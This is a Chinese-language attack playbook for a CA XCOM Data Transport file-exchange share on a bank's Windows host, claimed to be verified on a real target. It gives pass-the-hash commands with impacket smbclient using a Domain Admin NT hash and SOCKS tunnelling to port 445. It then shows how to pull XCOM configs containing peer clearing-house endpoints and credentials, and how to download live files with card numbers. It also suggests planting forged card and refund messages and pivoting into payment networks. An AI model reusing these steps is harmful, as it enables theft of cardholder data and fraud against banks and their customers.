# CA XCOM Data Transport 文件交换共享（SMB \\<HOST>\xcom）审计与复现

> 已在单一真实目标上验证：以 Domain Admin 的 NT 哈希 PtH 读取 \xcom 共享，配置文件与当日业务报文均可完整下载。
> 复用时把 &lt;HOST&gt; / &lt;DOMAIN&gt; / &lt;admin_user&gt; / &lt;NT_HASH&gt; 换成实际值。

## 1. 适用面与前置条件

- 目标：Windows 主机上的 CA XCOM Data Transport（常见 r11.x），其工作/配置目录被做成 SMB 共享，共享名常见 `xcom`（也可能 `XCOM`、`xcom_root`、`XCOM_DATA`、`xfer`）。
- 典型布局：
  - `XCOM - Config Envios.xml`（或 `*.xml` / `Config*.xml`）：XCOM 传输配置，含 `<REMOTE IPADDRESS= PORT=>`、`<LOGON USER= PASSWORD= KEY=>`、`<FILEACCESS USER= PASSWORD=>`。
  - `recibe/`（接收）、`send/` 或 `out/`（发送）：真正的业务交换区，文件名多为 6–8 位无扩展名代码（如 `sc102fs`、`bo334d`、`g5618l`）。
- 所需权限：
  1. 一个对目标主机有管理权（本地管理员或域管理员）的账号 NT 哈希，用于 NTLM PtH；
  2. 到 `<HOST>:445` 的网络可达（直连 / SOCKS / 端口转发均可）。
- 反例（用于确认权限门槛）：同域普通服务账号对该主机 `net view` 通常返回 Access denied —— 说明这不是匿名/弱口令共享，而是“拿到的哈希级别决定能看多远”。

## 2. 打通 445（内网穿透场景）

```bash
# 已有 socks（示例：suo5 监听 127.0.0.1:1111）时，把目标 445 映射到本地
python3 fwd.py --socks 127.0.0.1:1111 --listen 127.0.0.1:10045 --target <HOST>:445
# 也可以让 impacket 直接走 socks（import socket + socks.socksocket 猴补丁），或干脆在已控主机上执行
```

## 3. 枚举共享（第一判据）

```bash
smbclient.py -hashes :<NT_HASH> -no-pass '<DOMAIN>/<admin_user>@<HOST>'
# 交互内：
shares
```

期望输出形如：

```
Share Name   Type   Comment
----------   ----   -------
C$           DISK   Default share
...
xcom         DISK
```

判据：出现 `xcom  DISK` 即说明交换共享可直接挂载。顺手记下同机的 `C$` / 应用共享（后续取配置/取证可能用到）。

若使用端口转发（本地 10045 → 目标 445），把登录串写成 `'<DOMAIN>/<admin_user>@127.0.0.1'` 并加 `-target-ip <HOST>` 更稳。

## 4. 读配置：对端端点 + 交换账号（第二判据）

```bash
use xcom
ls
get "XCOM - Config Envios.xml"
```

回显中关注这几类字段：

```xml
<REMOTE CPUTYPE="WINDOWSNT" IPADDRESS="<PEER_IP>" PORT="8045" TCP SECURE="YES" ...>
  <LOGON KEY="<KEY_ID>" PASSWORD="<ENCRYPTED_BLOB>" USER="<REMOTE_USER>"/>
  <FILEACCESS USER="<LOCAL_USER>" PASSWORD="<ENCRYPTED_BLOB>"/>
</REMOTE>
```

判定与价值：

- `IPADDRESS/PORT` = 对端机构（清算/卡组织/收单方）的 XCOM 端点；若该网段可达，可进一步冒充本行发起交换（需评估授权）。
- `LOGON USER` = 本行在该通道上的提交账号；`FILEACCESS USER` = 对端拉取文件用的账号。
- `KEY` 是 XCOM 口令加密所用的密钥标识（密码字段为密文），同一 XCOM 安装内多个账号常共用同一 KEY；配置本身即可用于离线还原或直接复用。
- 除 XML 外，同目录还可能有 `*.log`、`transfers/`、`*config*.dat`，一并 `ls -la` 看时间戳最新者。

## 5. 读取交换区：业务报文（第三判据）

```bash
cd recibe
ls                    # 看文件名/大小/时间戳，挑当日最新
get bo334d
get sc102fs
get g5618l
```

典型内容（脱敏）：

```
0187BO334D ...                      # 报文头：机构号 + 文件类型
FIRST DATA CONO SUR                 # 清算方/处理方
SISTEMA DE COBRANZAS Y AJUSTES      # 催收与调整
ENTIDAD PRESENTANTE: 00187 <BANK>   # 提交机构
... 16 位卡号字段 ...                # PAN 级数据
PAGOS A COMERCIOS                   # 商户付款明细
```

判据：文件能完整下载（大小与 `ls` 一致）且正文含明文业务字段（机构号、卡号、金额、商户号）。
注意：这类目录是**活跃**的——时间戳为当日、文件数持续变化，说明是生产交换区而非归档。

## 6. 影响说明（写报告时用）

1. 机密性：PAN 级卡数据 + 清算/催收/商户结算报文可被完整批量下载。
2. 完整性：共享可写时，攻击者可投放伪造的卡冻结/解冻、调整、退款报文，或替换待发送文件 → 直接干预清算与卡停用指令。
3. 横向：配置文件给出的对端端点与交换账号是进入支付网络的下一个跳板（需另做授权评估）。

## 7. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| STATUS_ACCESS_DENIED（列共享即失败） | 哈希对应账号对该主机无管理权限 | 先做阴性对照：普通域账号 `net view \\<HOST>` 应同样 Access denied；换 DA/本地管理员哈希 |
| STATUS_LOGON_FAILURE | 哈希与用户名/域不匹配 | 确认 `-hashes :<NT>` 的冒号写法（LM 留空），域写 `<DOMAIN>` 而非 NetBIOS 别名 |
| Connection refused / timeout | 445 不可达 | 走 SOCKS/端口转发；用 `-target-ip` 指定真实 IP |
| 只看到 SYSVOL/NETLOGON | 仅普通域用户权限 | 该面需要更高权限，不要误判为“共享未暴露” |
| `ls` 报编码错/文件名乱码 | 中文或长文件名 | 用 `-codec cp936`（或 gbk）重试；或先 `ls` 拿完整名再 `get` |
| get 失败 “file is in use” | 交换进程正在写 | 换稍早时间戳的文件，或复制到本地后再解析；切勿写回 |